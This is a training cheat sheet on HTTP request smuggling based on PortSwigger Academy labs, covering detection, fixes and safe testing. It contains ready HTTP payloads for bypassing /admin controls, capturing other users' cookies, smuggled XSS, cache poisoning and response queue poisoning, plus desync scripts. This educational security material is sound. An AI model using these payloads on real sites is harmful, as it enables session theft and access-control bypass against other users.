# HTTP request smuggling

[Back to index](../README.md) | Source: PortSwigger Web Security Academy, *HTTP request smuggling*

Placeholders: `TARGET` is the vulnerable site, `EXPLOIT-SERVER` is a server you control, `SESSION` is your session cookie and `CORRECT` means "let Burp calculate the length". `\r\n` in an HTTP/2 header is a real line break (Shift + Return in the Inspector).

## Description

Many sites have a front-end server (proxy, CDN, load balancer) that sends the requests of all users to a back-end server through **the same connection**, one after another. Both must agree on where each request ends.

If they do not agree, part of the attacker's request stays in the connection and is **added to the start of the next request**, which may be another user's.

HTTP/1 has two ways to indicate the length: `Content-Length` (CL, in bytes) and `Transfer-Encoding: chunked` (TE, in pieces with their size in hexadecimal, ending in `0`).

| Type | Front-end uses | Back-end uses |
| --- | --- | --- |
| CL.TE | Content-Length | Transfer-Encoding |
| TE.CL | Transfer-Encoding | Content-Length |
| TE.TE | Both support TE, but one can be made to ignore it by obfuscating the header | |
| H2.CL | HTTP/2 length | An injected Content-Length |
| H2.TE | HTTP/2 length | An injected Transfer-Encoding |
| CL.0 | Content-Length | Ignores the body |
| 0.CL | Ignores Content-Length | Content-Length |
| Client-side desync (CSD) | The victim's **browser** | Ignores the body |
| Pause-based | Waits for the body | Stops waiting, but keeps the connection open |

HTTP/2 from end to end is not vulnerable to the classic variants. The problem is **downgrading**: the front-end speaks HTTP/2 with the client and rewrites the request to HTTP/1 for the back-end.

**Impact:** avoiding front-end controls, stealing requests and sessions, XSS without interaction, cache poisoning.

## How to detect it

**Preparation in Repeater**

- Choose HTTP/1 or HTTP/2 in Inspector > Request attributes.
- For TE.CL, turn off "Update Content-Length".
- For TE.CL, include the two line breaks after the final `0`.
- The HTTP Request Smuggler extension automates the search and corrects lengths.

**1. By time.** Try CL.TE first: the TE.CL test can affect other users if the site is CL.TE.

CL.TE: the back-end waits for another chunk.

```http
POST / HTTP/1.1
Host: TARGET
Transfer-Encoding: chunked
Content-Length: 4

1
A
X
```

TE.CL: the back-end waits for more bytes.

```http
POST / HTTP/1.1
Host: TARGET
Transfer-Encoding: chunked
Content-Length: 6

0

X
```

**2. By different response.** Send an attack that leaves `GET /404...` in the connection, and then a normal request. If the normal one receives a 404, it is confirmed. Use:

- **Different connections** for the attack and the normal request. (For CL.0 and CSD it is the opposite: the same connection.)
- The same URL and parameters, so that they reach the same back-end.
- Several attempts, because there may be a load balancer or other traffic.

| Observation | Possible cause |
| --- | --- |
| Delay in the CL.TE test | CL.TE |
| Delay in the TE.CL test | TE.CL |
| Every second request gives 404 | Prefix added correctly |
| Immediate response with a `Content-Length` longer than the body | CL.0 or CSD |
| HTTP/1 response inside an HTTP/2 body | Request tunnelling |

## How to fix or prevent it

1. Use HTTP/2 from end to end and disable downgrading.
2. If you cannot, validate the rewritten request: reject line breaks in headers, colons in header names and spaces in the method.
3. The front-end must normalize ambiguous requests. The back-end must reject them and **close the connection**.
4. Never assume that a request has no body.
5. Close the connection after a server error.
6. Turning off connection reuse helps, but it does not prevent request tunnelling.

Turning off back-end connection reuse, as a temporary measure (not from the Academy):

```haproxy
# HAProxy: does not share back-end connections between clients
http-reuse never
```

```nginx
# Nginx: one back-end connection per request (reuse is the default since 1.29.7)
proxy_http_version 1.0;
proxy_set_header Connection "close";
```

Keep the proxy, web server and framework updated: many cases are product vulnerabilities.

## Techniques and payloads

### 1. CL.TE

```http
POST / HTTP/1.1
Host: TARGET
Content-Type: application/x-www-form-urlencoded
Content-Length: 35
Transfer-Encoding: chunked

0

GET /404 HTTP/1.1
X-Ignore: X
```

There is no line break after the final `X`: the next request's first line is added there and is neutralized.

Labs:

- HTTP request smuggling, basic CL.TE vulnerability (Practitioner)
- HTTP request smuggling, confirming a CL.TE vulnerability via differential responses (Practitioner)

### 2. TE.CL

```http
POST / HTTP/1.1
Host: TARGET
Content-Type: application/x-www-form-urlencoded
Content-Length: 4
Transfer-Encoding: chunked

5e
POST /404 HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 15

x=1
0


```

`5e` is the length in hexadecimal of everything from `POST /404` to `x=1`. `Content-Length: 4` covers only `5e` and its line break.

Labs:

- HTTP request smuggling, basic TE.CL vulnerability (Practitioner)
- HTTP request smuggling, confirming a TE.CL vulnerability via differential responses (Practitioner)

### 3. TE.TE: obfuscate the header

**When:** both support chunked. Look for a variant that only one accepts:

```text
Transfer-Encoding: xchunked
Transfer-Encoding : chunked
Transfer-Encoding:[tab]chunked
[space]Transfer-Encoding: chunked
X: X[\n]Transfer-Encoding: chunked
```

Or repeat the header:

```text
Transfer-Encoding: chunked
Transfer-encoding: cow
```

Then continue as CL.TE or TE.CL.

Lab: HTTP request smuggling, obfuscating the TE header (Practitioner)

### 4. Avoid front-end controls

**When:** the front-end blocks `/admin`, but the back-end does not check it again.

```http
POST / HTTP/1.1
Host: TARGET
Content-Type: application/x-www-form-urlencoded
Content-Length: 116
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
Host: localhost
Content-Type: application/x-www-form-urlencoded
Content-Length: 10

x=
```

**What is new:** `Content-Length: 10` with a shorter body. The next request goes into the body `x=`, and its `Host` does not conflict with ours.

Labs:

- Exploiting HTTP request smuggling to bypass front-end security controls, CL.TE vulnerability (Practitioner)
- Exploiting HTTP request smuggling to bypass front-end security controls, TE.CL vulnerability (Practitioner)

### 5. Reveal the headers that the front-end adds

**When:** a parameter is reflected in the response. Put it last, with a long `Content-Length`: the next request, already rewritten, is reflected.

```http
POST / HTTP/1.1
Host: TARGET
Content-Type: application/x-www-form-urlencoded
Content-Length: CORRECT
Transfer-Encoding: chunked

0

POST / HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 200
Connection: close

search=test
```

You can then smuggle those headers with other values, such as an internal IP address or a client certificate name (`X-Client-Cert-Name: administrator`).

Lab: Exploiting HTTP request smuggling to reveal front-end request rewriting (Practitioner)

### 6. Capture other users' requests

**When:** a function stores text (comments, profile). The same idea, but storing it:

```http
POST /article/reply HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 400
Cookie: session=SESSION

csrf=TOKEN&articleId=5&name=a&email=a@example.com&website=&comment=
```

Increase `Content-Length` little by little until you see the cookie. If there is a timeout, it is too large. In a form, the text is cut at the first `&`. If the back-end requires a `Host` header, add it to the smuggled request.

Lab: Exploiting HTTP request smuggling to capture other users' requests (Practitioner)

### 7. XSS without interaction

**When:** there is a reflected XSS, even in a header that the victim's browser would not send modified.

```http
GET /article?articleId=5 HTTP/1.1
User-Agent: a"/><script>alert(1)</script>
Content-Type: application/x-www-form-urlencoded
Content-Length: 5

x=1
```

Lab: Exploiting HTTP request smuggling to deliver reflected XSS (Practitioner)

### 8. Redirect and cache poisoning

**When:** a redirect uses `Host`, and the front-end has a cache.

```http
GET /article/next?articleId=3 HTTP/1.1
Host: EXPLOIT-SERVER
Content-Type: application/x-www-form-urlencoded
Content-Length: 10

x=1
```

Immediately after, request a script (`/assets/js/app.js`). The cache stores the redirect for that file, and every visitor loads yours.

Lab: Exploiting HTTP request smuggling to perform web cache poisoning (Expert)

### 9. Cache deception

**When:** the front-end caches static files, and a private page has no anti-cache headers.

```http
GET /profile HTTP/1.1
X-Ignore: X
```

The victim's next request, with their cookie, is added here. If they were requesting an image, their private page is stored with the image's URL. You do not know which one: check all static files.

Lab: Exploiting HTTP request smuggling to perform web cache deception (Expert)

### 10. H2.CL

**When:** the site offers HTTP/2, and the front-end copies your `Content-Length` when downgrading.

```http
POST / HTTP/2
Host: TARGET
Content-Length: 0

GET /resources HTTP/1.1
Host: EXPLOIT-SERVER
Content-Length: 5

x=1
```

**Identify:** with the body `SMUGGLED`, every second request gives a 404.

Lab: H2.CL request smuggling (Practitioner)

### 11. H2.TE and response queue poisoning

**When:** you can smuggle a **complete** request. The back-end gives two responses, the front-end expects one, and from there each user receives another's response.

```http
POST /x HTTP/2
Host: TARGET
Transfer-Encoding: chunked

0

GET /x HTTP/1.1
Host: TARGET


```

End with two line breaks. `/x` does not exist, so your own responses are 404, and any other code belongs to someone else.

**Careful:** it breaks the site for every user on that connection. Do not do it in production.

Lab: Response queue poisoning via H2.TE request smuggling (Practitioner)

### 12. HTTP/2 with line breaks in a header

**When:** the front-end removes `Transfer-Encoding`, but does not look for line breaks in the values.

| Name | Value |
| --- | --- |
| `foo` | `bar\r\nTransfer-Encoding: chunked` |

When rewriting it to HTTP/1, it becomes two headers.

To split the whole request, without needing a body:

| Name | Value |
| --- | --- |
| `foo` | `bar\r\n\r\nGET /x HTTP/1.1\r\nHost: TARGET` |

If the front-end adds `Host` at the end, the first request is left without it. Put one before the split: `bar\r\nHost: TARGET\r\n\r\nGET /x HTTP/1.1`.

Labs:

- HTTP/2 request smuggling via CRLF injection (Practitioner)
- HTTP/2 request splitting via CRLF injection (Practitioner)

**Other points of injection in HTTP/2** (theory): in the header name, in `:path`, in `:method` (`GET /admin HTTP/1.1`), in `:scheme`, or two `:path` headers.

### 13. Request tunnelling

**When:** the front-end does not share connections. You cannot affect others, but you can hide a request from the front-end.

**Reveal internal headers** by injecting in the **name** of the header:

| Name | Value |
| --- | --- |
| `foo: bar\r\nContent-Length: 500\r\n\r\nsearch=x` | `xyz` |

The body must be longer than 500 bytes. The front-end's headers are left inside `search`.

**See the hidden response** with `HEAD`: the front-end reads as many bytes as `Content-Length` says, and shows the start of the second response.

| Name | Value |
| --- | --- |
| `:method` | `HEAD` |
| `foo: bar\r\n\r\nGET /admin HTTP/1.1\r\nX-Client-Cert-Name: administrator\r\n\r\n` | `xyz` |

If it says that bytes are missing, use a `:path` that returns a shorter page.

Lab: Bypassing access controls via HTTP/2 request tunnelling (Expert)

### 14. Cache poisoning with tunnelling

**When:** there is a cache, and `:path` accepts line breaks.

| Name | Value |
| --- | --- |
| `:method` | `HEAD` |
| `:path` | `/?cb=1 HTTP/1.1\r\nHost: TARGET\r\n\r\nGET /resources?<script>alert(1)</script> HTTP/1.1\r\nFoo: bar` |

**What is new:** the response has the headers of the first (`text/html`) and the body of the second. An XSS that was harmless in a redirect or in JSON now runs. Add padding after `</script>` until it exceeds the original page's length.

Lab: Web cache poisoning via HTTP/2 request tunnelling (Expert)

### 15. CL.0

**When:** the back-end ignores the body on some paths: static files, redirects, or paths that cause an error.

Two tabs in a group, with "Send group in sequence (single connection)":

```http
POST /assets/img/logo.svg HTTP/1.1
Host: TARGET
Connection: keep-alive
Content-Type: application/x-www-form-urlencoded
Content-Length: CORRECT

GET /does-not-exist-123 HTTP/1.1
Foo: x
```

```http
GET / HTTP/1.1
Host: TARGET
```

If the second one gives a 404, it is vulnerable.

Lab: CL.0 request smuggling (Practitioner)

### 16. Client-side desync

**When:** same as CL.0, but with a request that a **browser** can send, and the server does not offer HTTP/2. It also works without a proxy.

**Identify:** a `POST` with `Content-Length: 1` and an empty body gets an immediate response. Then confirm it in Chrome, without Burp, from another domain:

```javascript
fetch('https://TARGET/', {
  method: 'POST',
  body: 'GET /does-not-exist-123 HTTP/1.1\r\nFoo: x',
  mode: 'cors',
  credentials: 'include'
}).catch(() => {
  fetch('https://TARGET/', { mode: 'no-cors', credentials: 'include' });
});
```

`mode: 'cors'` causes an error on purpose, so that the browser does not follow the redirect. In the Network tab, turn on the "Connection ID" column: both must share it.

It is then combined with block 6, to store the victim's request.

Lab: Client-side desync (Expert)

### 17. Pause-based

**When:** the server stops waiting for the body, responds and leaves the connection open. Example: Apache earlier than 2.4.53 in redirects such as `/resources`.

In Turbo Intruder:

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=1,
                           requestsPerConnection=100,
                           pipeline=False)
    engine.queue(target.req, pauseMarker=['\r\n\r\n'], pauseTime=61000)
    engine.queue(target.req)

def handleResponse(req, interesting):
    table.add(req)
```

The body is a complete request. If it also contains `\r\n\r\n` in the middle, make `pauseMarker` more specific, so that it pauses only once.

Lab: Server-side pause-based request smuggling (Expert)

### 18. 0.CL

**When:** the front-end does not see `Content-Length`, but the back-end does.

**Problem:** the back-end waits for a body that the front-end does not send, and both are blocked.

**Solution:** find a path that makes the back-end **respond before receiving the body** (early-response gadget), and then use a double desync: the first request makes the second one start in the wrong place, and that one affects the victim.

Known early-response gadgets are static files on Nginx, and reserved device names such as `/con` on IIS. The payload depends on the exact lengths of each request, so there is no generic one here. The article "HTTP/1.1 Must Die" describes the full process.

Lab: 0.CL request smuggling (Expert)

## Beyond the Academy

Additions that do not come from the Academy.

### Calculate the lengths

```python
CRLF = "\r\n"

def cl_te(host, prefix):
    body = "0" + CRLF * 2 + prefix
    return (f"POST / HTTP/1.1{CRLF}Host: {host}{CRLF}"
            f"Content-Type: application/x-www-form-urlencoded{CRLF}"
            f"Content-Length: {len(body.encode())}{CRLF}"
            f"Transfer-Encoding: chunked{CRLF * 2}{body}")

def te_cl(host, prefix):
    size = format(len(prefix.encode()), "x")
    body = size + CRLF + prefix + CRLF + "0" + CRLF * 2
    return (f"POST / HTTP/1.1{CRLF}Host: {host}{CRLF}"
            f"Content-Type: application/x-www-form-urlencoded{CRLF}"
            f"Content-Length: {len(size) + 2}{CRLF}"
            f"Transfer-Encoding: chunked{CRLF * 2}{body}")

print(cl_te("TARGET", "GET /404 HTTP/1.1" + CRLF + "X-Ignore: X"))
```

### More TE variants

```text
Transfer-Encoding: chunked, identity
Transfer-Encoding: "chunked"
Transfer-Encoding: chunked;x=1
Transfer_Encoding: chunked
```

### Newer variants to know

| Name | Idea |
| --- | --- |
| TE.0 | The back-end ignores the chunked body |
| Chunk extensions (`5;x`) | Each server treats a line break inside the extension differently |
| `Expect: 100-continue` | It changes when the body is read, and confuses some proxies |

### Safe testing

- Real users can receive your prefix. Agree on it before testing in production, and choose times with little traffic.
- Start with timing tests, and with a harmless prefix such as `GET /404`.
- Avoid response queue poisoning and capturing other people's requests. To prove the impact, affect only your own second request.

### Avoiding false positives

- **Pipelining is not smuggling.** If it works only when both requests use the same client connection, it may be normal HTTP/1.1 behaviour. Except in CL.0, CSD and pause-based cases, confirm it with separate connections.
- An isolated delay can come from the network. Compare it with a well-formed request, several times.
- For HTTP/1 tunnelling, two responses do not prove anything. In HTTP/2, an HTTP/1 response inside the body does.

## Review questions

Self-check questions on the causes, limits and defences of this topic. Click one to see its answer.

<details>
<summary>How is request smuggling told apart from normal pipelining?</summary>

In pipelining, the client sends two requests over its own connection and gets two responses, which is correct behaviour. Smuggling is shown when the prefix affects a request sent over a different client connection. For CL.0 and client-side desync, which reuse a connection, the evidence is that the server treats a declared body as a new request.

</details>

<details>
<summary>Why test CL.TE before TE.CL with the timing technique?</summary>

The TE.CL test sends an extra byte after the final chunk. If the site is in fact CL.TE, the front-end forwards that byte and it stays on the back-end connection, where it can corrupt another user's request.

</details>

<details>
<summary>The site supports HTTP/2. Why can it still be vulnerable?</summary>

The front-end may convert each request to HTTP/1.1 for the back-end. HTTP/2 has its own message length, so a false `content-length`, a `transfer-encoding` header or a line break inside a value has no effect until the conversion. The ambiguity appears in the rewritten request.

</details>

<details>
<summary>Does disabling back-end connection reuse solve the problem?</summary>

It stops one user's bytes from reaching another user's request. Request tunnelling remains possible: a hidden request inside the attacker's own can avoid front-end controls or reveal internal headers. The real fix is that both servers agree on the length, and reject ambiguous requests.

</details>

## References

- [HTTP desync attacks: Request smuggling reborn](https://portswigger.net/research/http-desync-attacks-request-smuggling-reborn)
- [HTTP/2: The sequel is always worse](https://portswigger.net/research/http2)
- [Browser-powered desync attacks: A new frontier in HTTP request smuggling](https://portswigger.net/research/browser-powered-desync-attacks)
- [HTTP/1.1 Must Die](https://portswigger.net/research/http1-must-die)
- [HTTP Request Smuggler (blog demo)](https://portswigger.net/research/http-desync-attacks-request-smuggling-reborn#demo)
